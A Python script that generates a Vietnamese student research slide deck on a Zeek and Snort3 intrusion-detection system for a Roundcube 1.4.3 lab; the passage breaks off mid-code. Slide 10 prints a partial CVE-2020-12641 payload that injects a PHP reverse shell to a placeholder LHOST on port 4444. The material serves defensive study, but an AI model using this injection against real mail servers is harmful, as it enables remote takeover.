#!/usr/bin/env python3
"""
Tạo slide PowerPoint cho NCKH: Hệ thống IDS giám sát Roundcube Webmail 1.4.3
Ngắn gọn, đúng trọng tâm, ~15 slides
"""

from pptx import Presentation
from pptx.util import Inches, Pt, Cm, Emu
from pptx.dml.color import RGBColor
from pptx.enum.text import PP_ALIGN
from pptx.util import Inches, Pt
import os

# ── Màu sắc chủ đạo ──────────────────────────────────────────
C_NAVY   = RGBColor(0x0D, 0x1B, 0x3E)   # Nền tối
C_BLUE   = RGBColor(0x1E, 0x5F, 0xC4)   # Xanh dương chính
C_CYAN   = RGBColor(0x00, 0xD4, 0xFF)   # Xanh nhấn
C_GREEN  = RGBColor(0x28, 0xC7, 0x6F)   # Xanh lá
C_RED    = RGBColor(0xE5, 0x4B, 0x4B)   # Đỏ / HIGH
C_ORANGE = RGBColor(0xFF, 0x8C, 0x00)   # Cam / MEDIUM
C_YELLOW = RGBColor(0xFF, 0xD7, 0x00)   # Vàng nhấn
C_WHITE  = RGBColor(0xFF, 0xFF, 0xFF)
C_LGRAY  = RGBColor(0xD0, 0xD8, 0xE8)   # Xám nhạt (text phụ)
C_CARD   = RGBColor(0x16, 0x27, 0x52)   # Card background

W = Inches(13.33)   # Widescreen 16:9
H = Inches(7.5)

prs = Presentation()
prs.slide_width  = W
prs.slide_height = H

BLANK = prs.slide_layouts[6]   # layout trống

# ── Helpers ───────────────────────────────────────────────────
def slide():
    return prs.slides.add_slide(BLANK)

def bg(s, color=C_NAVY):
    """Đặt màu nền toàn slide"""
    fill = s.background.fill
    fill.solid()
    fill.fore_color.rgb = color

def box(s, x, y, w, h, color, alpha=None):
    """Thêm hình chữ nhật màu"""
    shp = s.shapes.add_shape(1, Inches(x), Inches(y), Inches(w), Inches(h))
    shp.fill.solid()
    shp.fill.fore_color.rgb = color
    shp.line.fill.background()
    return shp

def txt(s, text, x, y, w, h, size=24, bold=False, color=C_WHITE,
        align=PP_ALIGN.LEFT, italic=False, wrap=True):
    """Thêm textbox"""
    txb = s.shapes.add_textbox(Inches(x), Inches(y), Inches(w), Inches(h))
    txb.word_wrap = wrap
    tf = txb.text_frame
    tf.word_wrap = wrap
    p = tf.paragraphs[0]
    p.alignment = align
    run = p.add_run()
    run.text = text
    run.font.size = Pt(size)
    run.font.bold = bold
    run.font.italic = italic
    run.font.color.rgb = color
    run.font.name = "Segoe UI"
    return txb

def txt_multi(s, lines, x, y, w, h, size=18, color=C_WHITE,
              bold_first=False, line_space=1.2):
    """Thêm textbox nhiều dòng dạng list"""
    txb = s.shapes.add_textbox(Inches(x), Inches(y), Inches(w), Inches(h))
    txb.word_wrap = True
    tf = txb.text_frame
    tf.word_wrap = True
    for i, line in enumerate(lines):
        p = tf.paragraphs[0] if i == 0 else tf.add_paragraph()
        p.space_after = Pt(4)
        run = p.add_run()
        run.text = line
        run.font.size = Pt(size)
        run.font.bold = (bold_first and i == 0)
        run.font.color.rgb = color
        run.font.name = "Segoe UI"
    return txb

def accent_bar(s, y=0.85, color=C_CYAN):
    """Thanh màu nhấn ngang phía trên"""
    box(s, 0, y, 13.33, 0.08, color)

def header_bar(s, title, subtitle="", bar_color=C_BLUE):
    """Header slide"""
    box(s, 0, 0, 13.33, 1.3, bar_color)
    txt(s, title,    0.35, 0.12, 12, 0.65, size=32, bold=True,  color=C_WHITE)
    if subtitle:
        txt(s, subtitle, 0.35, 0.80, 12, 0.45, size=17, bold=False, color=C_LGRAY)

def slide_num(s, n, total=15):
    txt(s, f"{n} / {total}", 12.4, 7.1, 0.9, 0.35,
        size=13, color=C_LGRAY, align=PP_ALIGN.RIGHT)

def img_placeholder(s, x, y, w, h, label):
    """Khung giữ chỗ ảnh – màu card + border"""
    shp = s.shapes.add_shape(1, Inches(x), Inches(y), Inches(w), Inches(h))
    shp.fill.solid()
    shp.fill.fore_color.rgb = C_CARD
    shp.line.color.rgb = C_CYAN
    shp.line.width = Pt(1.5)
    txt(s, f"[ẢNH: {label}]", x + 0.1, y + h/2 - 0.25,
        w - 0.2, 0.5, size=14, color=C_CYAN, align=PP_ALIGN.CENTER)

def bullet_card(s, x, y, w, h, icon, title, body, icon_color=C_CYAN):
    """Card nhỏ: icon | title + body"""
    box(s, x, y, w, h, C_CARD)
    shp = s.shapes.add_shape(1, Inches(x), Inches(y), Inches(w), Inches(h))
    shp.fill.solid()
    shp.fill.fore_color.rgb = C_CARD
    shp.line.color.rgb = icon_color
    shp.line.width = Pt(1.2)
    txt(s, icon,  x+0.15, y+0.05, 0.6, 0.5, size=22, color=icon_color, bold=True)
    txt(s, title, x+0.6,  y+0.05, w-0.7, 0.4, size=15, color=C_WHITE,  bold=True)
    txt(s, body,  x+0.6,  y+0.45, w-0.7, h-0.55, size=13, color=C_LGRAY, wrap=True)

prompts = {}   # thu thập prompt Gemini

# ══════════════════════════════════════════════════════════════
# SLIDE 1 – TRANG BÌA
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s, C_NAVY)
accent_bar(s, 0, C_BLUE)
accent_bar(s, 7.42, C_CYAN)

# Gradient band
box(s, 0, 0.7, 13.33, 6.1, RGBColor(0x10, 0x22, 0x48))

# Logo placeholder
img_placeholder(s, 0.4, 1.0, 1.6, 1.6, "Logo HVKTQS")

txt(s, "HỌC VIỆN KỸ THUẬT QUÂN SỰ", 2.2, 1.0, 11, 0.5,
    size=17, color=C_LGRAY, bold=False)
txt(s, "NGHIÊN CỨU KHOA HỌC 2026", 2.2, 1.55, 11, 0.45,
    size=14, color=C_CYAN)

# Tiêu đề chính
box(s, 0.3, 2.7, 12.7, 0.06, C_CYAN)
txt(s, "XÂY DỰNG HỆ THỐNG PHÁT HIỆN\nXÂM NHẬP (IDS)",
    0.5, 2.85, 12, 1.5, size=42, bold=True, color=C_WHITE, align=PP_ALIGN.CENTER)
txt(s, "Giám sát & Phân tích Tấn công trên Roundcube Webmail 1.4.3",
    0.5, 4.5, 12.3, 0.6, size=21, color=C_CYAN, align=PP_ALIGN.CENTER)
box(s, 0.3, 5.2, 12.7, 0.06, C_CYAN)

txt(s, "Sinh viên: Phan Thanh Tùng   |   Tháng 3 / 2026",
    0.5, 5.5, 12.3, 0.5, size=16, color=C_LGRAY, align=PP_ALIGN.CENTER)

prompts['Slide 1'] = """Vẽ logo Học viện Kỹ thuật Quân sự Việt Nam dạng tròn: nền xanh lá đậm, viền vàng, chữ "HỌC VIỆN KỸ THUẬT QUÂN SỰ" vòng quanh, ở giữa là hình nguyên tử (electron orbit) + sao đỏ + lá cờ nhỏ. Phong cách vector, nền trong suốt (PNG). Kích thước 500x500px."""

# ══════════════════════════════════════════════════════════════
# SLIDE 2 – ĐẶT VẤN ĐỀ
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Đặt Vấn Đề", "Tại sao cần hệ thống IDS cho Webmail?")
accent_bar(s, 7.42, C_CYAN)
slide_num(s, 2)

# 3 card problem
cards = [
    ("⚠️", "Email Server – Mục tiêu hàng đầu",
     "Tấn công nhắm webmail tăng 30-40%/năm\n(Kaspersky 2024)"),
    ("🔓", "Roundcube 1.4.3 – Lỗ hổng RCE",
     "CVE-2020-12641 | CVSS 9.8 Critical\nim_convert_path injection → reverse shell"),
    ("🔍", "Thiếu công cụ giám sát chuyên biệt",
     "Cần IDS tích hợp phân tích POST body\nvà dashboard trực quan realtime"),
]
for i, (icon, title, body) in enumerate(cards):
    bullet_card(s, 0.4 + i*4.3, 1.5, 4.0, 5.5, icon, title, body, C_RED)

# ══════════════════════════════════════════════════════════════
# SLIDE 3 – MỤC TIÊU & PHẠM VI
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Mục Tiêu Nghiên Cứu")
accent_bar(s, 7.42, C_GREEN)
slide_num(s, 3)

goals = [
    "🎯  Xây dựng môi trường thực nghiệm Roundcube 1.4.3 trên Docker",
    "🎯  Triển khai Zeek IDS bắt 100% traffic HTTP (kể cả POST body)",
    "🎯  Tích hợp 4.017 luật Snort3 để phát hiện tấn công web phổ biến",
    "🎯  Phát triển module HTTPPostBody – capture POST body realtime",
    "🎯  Dashboard web trực quan: biểu đồ + alert cards + log viewer",
    "🎯  Mô phỏng tấn công thực tế: recon, RCE, SQLi, XSS, Path Traversal",
]
txt_multi(s, goals, 0.5, 1.45, 12.4, 5.8, size=20, color=C_WHITE)

# ══════════════════════════════════════════════════════════════
# SLIDE 4 – KIẾN TRÚC TỔNG THỂ (ẢNH CHÍNH)
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Kiến Trúc Hệ Thống", "4 tầng Defense-in-Depth", C_BLUE)
accent_bar(s, 7.42, C_CYAN)
slide_num(s, 4)

img_placeholder(s, 0.4, 1.35, 12.5, 5.8, "Kiến trúc 4 tầng IDS")

prompts['Slide 4'] = """Vẽ sơ đồ kiến trúc hệ thống IDS 4 tầng, phong cách dark theme infographic, 16:9, landscape:

Layout ngang từ trái sang phải với 5 khối kết nối bằng mũi tên màu:

[ATTACKER - đỏ] ──đỏ──► [ROUNDCUBE 1.4.3 - xanh dương]
                                    │
                               Shared Namespace
                                    │
                          [ZEEK IDS - xanh lá] ──cam──► [FLASK + SNORT3 - cam] ──tím──► [DASHBOARD :82 - tím]

Chi tiết từng khối:
1. ATTACKER (xám đỏ): icon hacker laptop, text "SQLi / XSS / RCE / Traversal"
2. ROUNDCUBE 1.4.3 (xanh dương đậm): 7 mini-container chồng nhau: Web:81, SMTP:25/587, IMAP:143/993, MySQL, Rspamd, ClamAV, Redis. Logo Docker góc.
3. ZEEK IDS (xanh lá): icon kính lúp, "Packet Capture on eth0", list: http.log / http_post_body.log / conn.log / ssl.log
4. FLASK + SNORT3 (cam): icon shield, "4,017 Rules → 2,318 HTTP Rules", "Signature Matching"
5. DASHBOARD (tím): icon monitor, "port 82", mini alert cards HIGH(đỏ)/MEDIUM(vàng)/LOW(xanh)

Nền: #0D1B3E. Font sans-serif trắng. Mũi tên có nhãn: "Attack Traffic" (đỏ), "Raw Packets" (xanh lá), "Logs TSV" (cam), "Alerts" (tím). Kích thước 1920x1080px."""

# ══════════════════════════════════════════════════════════════
# SLIDE 5 – HỆ THỐNG MỤC TIÊU (ROUNDCUBE)
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Hệ Thống Mục Tiêu – Roundcube 1.4.3",
           "8 Docker services mô phỏng mail server thực tế", C_BLUE)
accent_bar(s, 7.42, C_BLUE)
slide_num(s, 5)

# Bảng services – 2 cột
left = [
    ("web",    "PHP 7.4 + Nginx",  "port 81",  C_BLUE),
    ("mta",    "Postfix SMTP",     "port 25/587", C_ORANGE),
    ("mda",    "Dovecot IMAP",     "port 143/993", RGBColor(0x8A,0x2B,0xE2)),
    ("db",     "MySQL",            "internal",  C_GREEN),
]
right = [
    ("filter", "Rspamd",           "internal",  C_YELLOW),
    ("virus",  "ClamAV",           "internal",  C_RED),
    ("redis",  "Redis 7.0",        "internal",  RGBColor(0xDC,0x14,0x3C)),
    ("ssl",    "OpenSSL",          "internal",  C_LGRAY),
]

for i, (name, tech, port, col) in enumerate(left):
    y = 1.5 + i * 1.38
    box(s, 0.35, y, 5.9, 1.15, C_CARD)
    shp = s.shapes.add_shape(1, Inches(0.35), Inches(y), Inches(0.18), Inches(1.15))
    shp.fill.solid(); shp.fill.fore_color.rgb = col
    shp.line.fill.background()
    txt(s, name, 0.65, y+0.08, 2, 0.45, size=17, bold=True,  color=col)
    txt(s, tech, 0.65, y+0.52, 3.2, 0.38, size=14, color=C_WHITE)
    txt(s, port, 3.9,  y+0.08, 2.2, 0.45, size=14, color=C_CYAN, bold=True)

for i, (name, tech, port, col) in enumerate(right):
    y = 1.5 + i * 1.38
    box(s, 6.85, y, 5.9, 1.15, C_CARD)
    shp = s.shapes.add_shape(1, Inches(6.85), Inches(y), Inches(0.18), Inches(1.15))
    shp.fill.solid(); shp.fill.fore_color.rgb = col
    shp.line.fill.background()
    txt(s, name, 7.15, y+0.08, 2, 0.45, size=17, bold=True,  color=col)
    txt(s, tech, 7.15, y+0.52, 3.2, 0.38, size=14, color=C_WHITE)
    txt(s, port, 10.4, y+0.08, 2.2, 0.45, size=14, color=C_CYAN, bold=True)

# Lỗ hổng nổi bật
box(s, 0.35, 7.02, 12.4, 0.38, RGBColor(0x5A, 0x10, 0x10))
txt(s, "⚠  Installer bật (/webmail/installer/) → Điểm khai thác CVE-2020-12641",
    0.5, 7.04, 12, 0.34, size=15, bold=True, color=C_RED)

# ══════════════════════════════════════════════════════════════
# SLIDE 6 – ZEEK IDS & MODULE HTTPPostBody
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Zeek IDS – Thu Thập Lưu Lượng Mạng",
           "Shared network namespace + module HTTPPostBody tùy chỉnh", C_GREEN)
accent_bar(s, 7.42, C_GREEN)
slide_num(s, 6)

# Trái – Cơ chế
box(s, 0.3, 1.4, 5.8, 5.8, C_CARD)
txt(s, "⚙  Cơ chế bắt gói tin", 0.5, 1.5, 5.4, 0.5,
    size=17, bold=True, color=C_GREEN)
mech = [
    "network_mode: container:roundcube_143-web-1",
    "→ Zeek ngồi ngay trong Roundcube",
    "",
    "cap_add: NET_RAW, NET_ADMIN",
    "→ Bắt raw packet trên eth0",
    "",
    "zeek -C -i eth0 monitor.zeek",
    "→ Capture 100% HTTP traffic",
]
txt_multi(s, mech, 0.5, 2.05, 5.5, 5.0, size=15, color=C_WHITE)

# Giữa – Log files
box(s, 6.4, 1.4, 3.1, 5.8, C_CARD)
txt(s, "📂  Log files", 6.6, 1.5, 2.8, 0.5, size=17, bold=True, color=C_CYAN)
logs = ["http.log","http_post_body.log","conn.log","dns.log",
        "ssl.log","files.log","mysql.log","weird.log"]
for i, lg in enumerate(logs):
    c = C_CYAN if "post_body" in lg else C_LGRAY
    bold = "post_body" in lg
    txt(s, "▶  " + lg, 6.55, 2.1 + i*0.62, 2.9, 0.55,
        size=13, color=c, bold=bold)

# Phải – HTTPPostBody flow
box(s, 9.7, 1.4, 3.3, 5.8, C_CARD)
txt(s, "🔑  HTTPPostBody", 9.9, 1.5, 3.0, 0.5, size=17, bold=True, color=C_YELLOW)
steps = [
    "http_request()",
    "→ Tạo record Info{}",
    "http_header()",
    "→ Content-Type, Host",
    "http_entity_data()",
    "→ Nối body (≤ 4KB)",
    "http_end_entity()",
    "→ Ghi log + xóa RAM",
]
for i, st in enumerate(steps):
    c = C_YELLOW if st.startswith("http_") else C_WHITE
    txt(s, st, 9.9, 2.1 + i*0.62, 3.0, 0.55, size=13, color=c, bold=st.startswith("http_"))

# ══════════════════════════════════════════════════════════════
# SLIDE 7 – SNORT3 RULE ENGINE
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Snort3 Rule Engine – Phát Hiện Tấn Công",
           "4.017 luật → lọc còn 2.318 HTTP rules → matching realtime", C_ORANGE)
accent_bar(s, 7.42, C_ORANGE)
slide_num(s, 7)

# Trái – stats
for i, (val, label, col) in enumerate([
    ("4.017",  "Tổng số rules",     C_WHITE),
    ("2.318",  "HTTP rules",         C_CYAN),
    ("3",       "Mức severity",      C_YELLOW),
]):
    box(s, 0.3 + i*2.85, 1.45, 2.55, 1.5, C_CARD)
    txt(s, val,   0.45 + i*2.85, 1.55, 2.3, 0.75,
        size=36, bold=True, color=col, align=PP_ALIGN.CENTER)
    txt(s, label, 0.45 + i*2.85, 2.3,  2.3, 0.55,
        size=14, color=C_LGRAY, align=PP_ALIGN.CENTER)

# Severity cards
sev = [
    ("🔴 HIGH",   C_RED,    "web-application-attack\nattempted-admin | shellcode\ntrojan-activity | DoS"),
    ("🟡 MEDIUM", C_ORANGE, "attempted-recon\nsuspicious-login\nnetwork-scan"),
    ("🟢 LOW",    C_GREEN,  "misc-activity\nprotocol-command-decode\nstring-detect"),
]
for i, (label, col, types) in enumerate(sev):
    box(s, 0.3 + i*4.3, 3.15, 4.05, 4.1, C_CARD)
    shp2 = s.shapes.add_shape(1, Inches(0.3+i*4.3), Inches(3.15), Inches(4.05), Inches(0.08))
    shp2.fill.solid(); shp2.fill.fore_color.rgb = col; shp2.line.fill.background()
    txt(s, label, 0.5+i*4.3, 3.28, 3.7, 0.55, size=20, bold=True, color=col)
    txt(s, types, 0.5+i*4.3, 3.95, 3.7, 3.1, size=16, color=C_WHITE)

# Rule ví dụ
box(s, 0.3, 7.05, 12.7, 0.38, RGBColor(0x1A, 0x1A, 0x2E))
txt(s, 'alert tcp $EXTERNAL_NET any -> $HTTP_SERVERS $HTTP_PORTS (msg:"SQL injection"; content:"UNION SELECT"; http_client_body; classtype:web-application-attack; sid:12345;)',
    0.45, 7.07, 12.5, 0.34, size=12, color=C_CYAN)

# ══════════════════════════════════════════════════════════════
# SLIDE 8 – QUY TRÌNH MATCHING
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Quy Trình Matching – URL Decode + Signature Check",
           "Mỗi dòng log × 2.318 rules → AND logic trên content + PCRE", C_BLUE)
accent_bar(s, 7.42, C_CYAN)
slide_num(s, 8)

img_placeholder(s, 0.4, 1.35, 7.2, 5.85, "Flowchart matching Snort rules")

prompts['Slide 8'] = """Vẽ flowchart quy trình matching Snort3 rules với Zeek log, dark background (#0D1B3E), 16:9 landscape:

Các bước từ trái sang phải (horizontal flowchart):

BOX XANH: "Zeek Log Row\nuri | host | method\nuser_agent | post_body"

→ BOX VÀNG: "URL Decode URI\n%2F→/ | %27→'"

→ BOX CAM (khung vòng lặp): "Loop 2,318 HTTP Rules"
  Bên trong:
  ┌ BOX XANH NHẠT: "Check content patterns (AND)"
  |   http_uri      → match URI
  |   http_client_body → match body
  |   http_header   → match Host+UA
  |   nocase        → lowercase cmp
  ├ THOI VÀNG: "All content match?"
  |   → No: "Next Rule" (mũi tên vòng lại)
  |   → Yes ↓
  ├ BOX XANH NHẠT: "Check PCRE regex"
  └ THOI VÀNG: "All PCRE match?"
      → No: "Next Rule"
      → Yes ↓

→ BOX ĐỎ TO: "CREATE ALERT 🚨\nSID | msg | classtype\nseverity | IP | timestamp"

→ BOX TÍM: "Alert JSON\nResponse"

Font: Segoe UI trắng. Mũi tên có nhãn. Kích thước 1920x1080px."""

# Giải thích bên phải
txt(s, "Logic matching:", 7.9, 1.5, 5.1, 0.5, size=18, bold=True, color=C_WHITE)
rules_info = [
    ("content: http_uri",         "→ Chỉ match trong URI"),
    ("content: http_client_body", "→ Chỉ match trong POST body"),
    ("content: http_header",      "→ Chỉ match trong Headers"),
    ("nocase",                    "→ Case-insensitive"),
    ("pcre:/pattern/i",           "→ Regex toàn trường"),
    ("AND logic",                 "→ Tất cả phải match"),
    ("1 alert / row",             "→ Dừng khi match đầu tiên"),
]
for i, (k, v) in enumerate(rules_info):
    y = 2.1 + i * 0.72
    txt(s, k, 7.9,  y, 3.0, 0.55, size=14, bold=True, color=C_CYAN)
    txt(s, v, 10.9, y, 2.4, 0.55, size=14, color=C_WHITE)

# ══════════════════════════════════════════════════════════════
# SLIDE 9 – DASHBOARD WEB UI
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Dashboard Web UI – Cổng 82",
           "Flask + Chart.js | Overview · IDS Alerts · Log Viewer", C_BLUE)
accent_bar(s, 7.42, C_CYAN)
slide_num(s, 9)

# ── Stat cards hàng trên (7 thẻ, từ screenshot thực tế) ──────
stats = [
    ("263",   "HTTP Requests",    C_CYAN),
    ("990",   "Connections",      C_GREEN),
    ("42",    "POST w/ Body",     C_ORANGE),
    ("16",    "IDS Alerts",       C_RED),
    ("0",     "High Severity",    RGBColor(0xFF,0x44,0x44)),
    ("4009",  "Snort Rules",      RGBColor(0xA8,0x55,0xF7)),
    ("2318",  "HTTP Rules Active",RGBColor(0x7C,0x3A,0xED)),
]
card_w = 1.72
for i, (val, label, col) in enumerate(stats):
    x = 0.3 + i * (card_w + 0.08)
    box(s, x, 1.38, card_w, 1.1, C_CARD)
    shp = s.shapes.add_shape(1, Inches(x), Inches(1.38), Inches(card_w), Inches(0.07))
    shp.fill.solid(); shp.fill.fore_color.rgb = col; shp.line.fill.background()
    txt(s, val,   x+0.08, 1.46, card_w-0.1, 0.5,  size=22, bold=True,  color=col,   align=PP_ALIGN.LEFT)
    txt(s, label, x+0.08, 1.88, card_w-0.1, 0.35, size=10, bold=False, color=C_LGRAY, align=PP_ALIGN.LEFT)

# ── Cột trái – Top URIs (dữ liệu thực) ───────────────────────
box(s, 0.3, 2.62, 5.8, 4.55, C_CARD)
txt(s, "Top URIs  (recon pattern rõ ràng)", 0.5, 2.72, 5.4, 0.42,
    size=14, bold=True, color=C_CYAN)
uris = [
    ("/webmail/?_task=mail&_action=refresh", "36", C_WHITE),
    ("/webmail/",                             "11", C_WHITE),
    ("/webmail/installer/",                   "4",  C_RED),
    ("/webmail/installer/?_step=1",           "6",  C_RED),
    ("/webmail/installer/index.php?_step=2",  "4",  C_RED),
    ("/.env",                                 "4",  C_ORANGE),
    ("/robots.txt  /sitemap.xml",             "4",  C_ORANGE),
    ("/login",                                "8",  C_WHITE),
]
for i, (uri, cnt, col) in enumerate(uris):
    y = 3.22 + i * 0.47
    bar_w = float(cnt) / 36 * 4.2
    box(s, 0.42, y+0.04, bar_w, 0.32, RGBColor(0x1E,0x3A,0x6E))
    txt(s, uri, 0.48, y, 3.8, 0.42, size=11, color=col)
    txt(s, cnt, 4.7,  y, 0.7, 0.42, size=11, bold=True, color=col, align=PP_ALIGN.RIGHT)

# ── Cột giữa – HTTP Methods + Status Codes ───────────────────
box(s, 6.3, 2.62, 3.3, 2.1, C_CARD)
txt(s, "HTTP Methods", 6.5, 2.72, 3.0, 0.38, size=14, bold=True, color=C_CYAN)
for i, (method, cnt, col) in enumerate([
    ("GET",  220, C_CYAN),
    ("POST",  42, C_ORANGE),
]):
    y = 3.18 + i * 0.6
    bw = cnt / 220 * 2.5
    box(s, 6.8, y+0.06, bw, 0.32, col)
    txt(s, method, 6.5, y, 0.6, 0.42, size=12, color=C_LGRAY)
    txt(s, str(cnt), 9.3, y, 0.5, 0.42, size=12, bold=True, color=col, align=PP_ALIGN.RIGHT)

box(s, 6.3, 4.85, 3.3, 2.32, C_CARD)
txt(s, "Status Codes", 6.5, 4.95, 3.0, 0.38, size=14, bold=True, color=C_CYAN)
for i, (code, cnt, col) in enumerate([
    ("200", 123, C_GREEN),
    ("404",  39, C_ORANGE),
    ("403",  16, C_RED),
    ("302",  13, C_YELLOW),
]):
    y = 5.42 + i * 0.42
    bw = cnt / 123 * 2.5
    box(s, 6.8, y+0.04, bw, 0.28, col)
    txt(s, code, 6.5, y, 0.5, 0.38, size=11, color=C_LGRAY)
    txt(s, str(cnt), 9.3, y, 0.5, 0.38, size=11, bold=True, color=col, align=PP_ALIGN.RIGHT)

# ── Cột phải – Alerts by Category ────────────────────────────
box(s, 9.75, 2.62, 3.25, 4.55, C_CARD)
txt(s, "Alerts by Category", 9.95, 2.72, 3.0, 0.38, size=14, bold=True, color=C_RED)
for i, (cat, cnt, col) in enumerate([
    ("attempted-recon",        7, C_ORANGE),
    ("web-application-activity", 9, C_RED),
]):
    y = 3.3 + i * 0.72
    bw = cnt / 9 * 2.4
    box(s, 9.95, y+0.06, bw, 0.32, col)
    txt(s, cat, 9.95, y, 2.8, 0.38, size=11, color=C_LGRAY)
    txt(s, str(cnt), 12.65, y, 0.3, 0.38, size=13, bold=True, color=col, align=PP_ALIGN.RIGHT)

# Chú thích nhận định
box(s, 9.75, 4.75, 3.25, 1.15, RGBColor(0x1A, 0x10, 0x30))
txt_multi(s, [
    "16 alerts = 100% recon phase",
    "0 HIGH → chưa khai thác RCE",
    "Installer path bị truy cập 10 lần",
], 9.9, 4.82, 3.05, 1.05, size=11, color=C_ORANGE)

# Services bar nhỏ dưới cùng
box(s, 9.75, 6.05, 3.25, 1.12, C_CARD)
txt(s, "Services phát hiện", 9.95, 6.1, 3.0, 0.35, size=12, bold=True, color=C_CYAN)
for i, (svc, cnt, col) in enumerate([
    ("http", 135, C_CYAN), ("mysql", 122, C_GREEN), ("imap_ssl", 71, C_YELLOW)
]):
    x = 9.95 + i * 1.05
    box(s, x, 6.5, 0.9, 0.22, col)
    txt(s, svc,     x,    6.72, 0.9, 0.25, size=9, color=C_LGRAY, align=PP_ALIGN.CENTER)
    txt(s, str(cnt),x,    6.35, 0.9, 0.25, size=10, bold=True, color=col, align=PP_ALIGN.CENTER)

prompts['Slide 9'] = """Vẽ mockup giao diện Dashboard IDS, dark theme (#0D1B3E), widescreen 16:9, chia làm 2 màn hình song song:

MÀN HÌNH TRÁI – Tab "Overview":
- Header: "Zeek IDS Dashboard" + nav tabs (Overview | IDS Alerts | Log Viewer)
- Hàng stat cards (7 thẻ nhỏ):
  HTTP Requests: 1,247 (xanh) | Connections: 3,891 (xanh lá) | POST: 156 (cam) | Alerts: 23 (đỏ) | HIGH: 8 (đỏ đậm) | Rules: 4,017 (tím) | HTTP Rules: 2,318 (tím nhạt)
- Biểu đồ Doughnut "HTTP Methods": GET 78% (xanh), POST 15% (cam), PUT 5%, DELETE 2%
- Bar chart "Alerts by Category" (web-attack, recon, misc)
- Bảng "Top URIs"

MÀN HÌNH PHẢI – Tab "IDS Alerts":
- Filter: Severity dropdown + Search bar
- 4 alert cards:
  🔴 HIGH | SID:100003 | PHP code injection | POST /installer | IP: 172.19.0.1
  🔴 HIGH | SQL injection UNION SELECT | POST /?_task=login
  🟡 MEDIUM | /etc/passwd access | GET /../../etc/passwd
  🟢 LOW | Normal HTTP request

- Mỗi card: viền trái màu severity, hiển thị thời gian

Font Segoe UI trắng. Kích thước 1920x1080px."""

# ══════════════════════════════════════════════════════════════
# SLIDE 10 – LỖ HỔNG CVE-2020-12641 & KHAI THÁC
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Khai Thác CVE-2020-12641 – RCE",
           "CVSS 9.8 Critical | im_convert_path injection → Reverse Shell", C_RED)
accent_bar(s, 7.42, C_RED)
slide_num(s, 10)

img_placeholder(s, 0.35, 1.4, 7.8, 4.6, "Attack flow diagram – 5 bước RCE")

prompts['Slide 10'] = """Vẽ sơ đồ tấn công RCE 5 bước, dark background, horizontal timeline từ trái sang phải:

Trên cùng: mũi tên ngang dài màu đỏ (Attack Timeline)

5 bước kết nối bằng mũi tên đỏ:
┌────────┐  ┌────────┐  ┌────────┐  ┌────────┐  ┌──────────┐
│STEP 1  │→ │STEP 2  │→ │STEP 3  │→ │STEP 4  │→ │STEP 5    │
│Enable  │  │Config  │  │Login   │  │Upload  │  │Reverse   │
│Installer│ │Inject  │  │& Token │  │TIFF    │  │Shell 🐚  │
│(Docker)│  │im_path │  │(CSRF)  │  │Trigger │  │port 4444 │
└────────┘  └────────┘  └────────┘  └────────┘  └──────────┘
 ⬜xám       🔴đỏ        🟡vàng      🟠cam       🔴đỏ đậm

Payload ở Step 2 (code block xanh nhỏ):
_im_convert_path = php -r '$s=fsockopen("LHOST",4444)...' #

Phía dưới thanh xanh lá "Zeek IDS Detection":
Step 2: http_post_body.log → Snort match "PHP code injection" → 🚨 HIGH ALERT
Step 4: http.log → "file upload attempt" → ⚠ MEDIUM

Kích thước 1920x1080px, font Segoe UI."""

# Bên phải – info
txt(s, "📋  Chi tiết lỗ hổng", 8.45, 1.5, 4.7, 0.5, size=17, bold=True, color=C_RED)
vuln = [
    ("CVE",    "2020-12641"),
    ("CVSS",   "9.8 – Critical"),
    ("Phiên bản", "Roundcube < 1.4.4"),
    ("Điểm vào", "/webmail/installer/"),
    ("Trigger", "Upload file ảnh (TIFF)"),
    ("Kết quả", "Reverse shell toàn quyền"),
]
for i, (k, v) in enumerate(vuln):
    y = 2.1 + i * 0.72
    txt(s, k + ":", 8.45, y, 2.1, 0.55, size=14, bold=True, color=C_LGRAY)
    txt(s, v,       10.55, y, 2.7, 0.55, size=14, color=C_WHITE)

# Payload
box(s, 0.35, 6.1, 7.8, 1.25, RGBColor(0x08, 0x10, 0x28))
txt(s, "Payload:", 0.5, 6.12, 2, 0.38, size=13, bold=True, color=C_CYAN)
txt(s, "_im_convert_path=php -r '$s=fsockopen(\"LHOST\",4444);\n$p=proc_open(\"/bin/sh\",[...], $io); ...' #",
    0.5, 6.5, 7.5, 0.78, size=12, color=C_GREEN)

# ══════════════════════════════════════════════════════════════
# SLIDE 11 – SCRIPT TẤN CÔNG MÔ PHỎNG
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Script Tấn Công Mô Phỏng",
           "recon.py (trinh sát) + ex1.py (khai thác RCE)", C_ORANGE)
accent_bar(s, 7.42, C_ORANGE)
slide_num(s, 11)

# recon.py card
box(s, 0.3, 1.45, 6.1, 5.85, C_CARD)
shp = s.shapes.add_shape(1, Inches(0.3), Inches(1.45), Inches(6.1), Inches(0.09))
shp.fill.solid(); shp.fill.fore_color.rgb = C_CYAN; shp.line.fill.background()
txt(s, "🔎  recon.py  (135 dòng – stdlib only)", 0.5, 1.6, 5.8, 0.55,
    size=17, bold=True, color=C_CYAN)
recon = [
    "• basic_info()     → Server headers, title",
    "• dir_scan()       → 30+ paths, 15 threads",
    "• check_installer() → Phát hiện /installer/",
    "• extract_links()  → Links & scripts",
    "• check_known_files() → .env, CHANGELOG",
    "• detect_version() → Phiên bản Roundcube",
    "",
    "→ IDS ghi nhận ~30 requests",
    "→ Snort: attempted-recon  MEDIUM",
]
txt_multi(s, recon, 0.5, 2.25, 5.7, 5.0, size=15, color=C_WHITE)

# ex1.py card
box(s, 6.85, 1.45, 6.1, 5.85, C_CARD)
shp2 = s.shapes.add_shape(1, Inches(6.85), Inches(1.45), Inches(6.1), Inches(0.09))
